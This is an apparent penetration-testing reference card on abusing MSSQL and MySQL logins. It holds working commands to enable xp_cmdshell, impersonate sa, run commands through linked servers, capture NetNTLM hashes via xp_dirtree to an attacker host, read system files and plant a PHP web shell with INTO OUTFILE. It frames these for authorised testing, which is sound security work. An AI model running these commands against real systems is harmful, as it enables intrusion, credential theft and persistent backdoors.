---
tool: Database attacks
slug: database-attacks
kind: technique
stages: [pre-compromise]
targets: [windows, linux]
category: MSSQL and MySQL from a login
platforms: [linux, network]
services: [mssql, mysql]
ports: [1433, 3306]
tags: [mssql, mysql, xp_cmdshell, linked-servers, command-execution, impersonation, xp_dirtree, openrowset, file-read]
attack: [T1190, T1059, T1078]
summary: Once you have a database login, turn it into command execution and credentials. On MSSQL that means xp_cmdshell, impersonation and linked servers; on MySQL, reading files and writing a web shell. The database is often the shortest path from a weak credential to a shell.
references:
  - The Hacker Recipes: MSSQL | https://www.thehacker.recipes/infra/protocols/mssql
  - HackTricks pentesting MSSQL | https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-mssql-microsoft-sql-server/index.html
---

## When to reach for it

You have a database credential from a config file, a spray or SQL injection, and want more than data. MSSQL runs as a service account (often with `SeImpersonatePrivilege`), so command execution there is a strong foothold. MySQL rarely runs code directly but can read local files and, with `FILE` privilege and a writable web root, drop a shell.

## MSSQL

Connect with impacket; from Linux `sqsh -S TARGET -U user -P pass -h` or from Windows `sqlcmd -S TARGET -U user -P pass` also work (end each `sqlcmd`/`sqsh` batch with `GO`). A bare username is SQL auth; adding `-windows-auth` or a domain/host uses Windows auth, and a local account is `.\user` or `SERVER\user`:

```bash
mssqlclient.py DOMAIN/user:pass@TARGET -windows-auth
```

Enumerate the data first — databases, tables, then dump what looks interesting:

```sql
SELECT name FROM master.dbo.sysdatabases;                 -- list databases
SELECT table_name FROM <db>.INFORMATION_SCHEMA.TABLES;    -- its tables
SELECT * FROM users;                                      -- dump a table
```

Enable and use command execution:

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

Find a login you can impersonate (sysadmin by default can impersonate anyone) or a linked server that may run as sysadmin, then hop:

```sql
SELECT b.name FROM sys.server_permissions a JOIN sys.server_principals b
  ON a.grantor_principal_id = b.principal_id WHERE a.permission_name = 'IMPERSONATE';
SELECT srvname, isremote FROM sysservers;                 -- isremote 0 = linked
EXECUTE AS LOGIN = 'sa'; SELECT IS_SRVROLEMEMBER('sysadmin'); -- 1 = you are now sysadmin; REVERT to undo
EXEC ('EXEC xp_cmdshell ''whoami'';') AT [LINKED\SERVER];
```

Read any readable file, and capture the service account's NetNTLM hash by pointing `xp_dirtree` (or `xp_subdirs`) at your Responder / `impacket-smbserver`:

```sql
SELECT * FROM OPENROWSET(BULK N'C:\Windows\win.ini', SINGLE_CLOB) AS x;  -- file read
EXEC xp_dirtree '\\YOUR_IP\share', 1, 1;                                 -- NetNTLM capture
```

When `xp_cmdshell` is off and you are sysadmin, Ole Automation (`sp_configure 'Ole Automation Procedures', 1` then `sp_OACreate`/`sp_OAMethod`) can write a web shell into a served directory instead.

## MySQL

Read a local file and write a web shell into the document root (needs `FILE` and `secure_file_priv` empty — check with `SHOW VARIABLES LIKE 'secure_file_priv';`):

```sql
SELECT LOAD_FILE('/etc/passwd');
SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE '/var/www/html/s.php';
```

Old MySQL 5.6.x servers carried an auth-bypass (CVE-2012-2122): retrying the *same* valid-user login a few hundred times could be accepted on a comparison bug — worth a scripted loop against a legacy target.

## Workflow

1. Confirm the service and privileges: `mssqlclient.py` then `SELECT IS_SRVROLEMEMBER('sysadmin');`, or enumerate impersonatable logins.
2. On MSSQL, enable `xp_cmdshell` (sysadmin) or impersonate / linked-server your way to it; catch the NetNTLM with `xp_dirtree` if direct exec is blocked.
3. On MySQL, read secrets with `LOAD_FILE` and drop a shell with `INTO OUTFILE` where the web root is writable.
4. Use the foothold or hash to escalate or move on.

## Notes

Enabling `xp_cmdshell`, impersonating logins and writing files all change server state and are logged, so confirm database abuse is in scope, prefer read-only checks first, and record what you enabled or wrote so it can be reverted. In-scope and authorised use only; credentials, hashes and files recovered here are sensitive loot to handle with the rest of the engagement data.
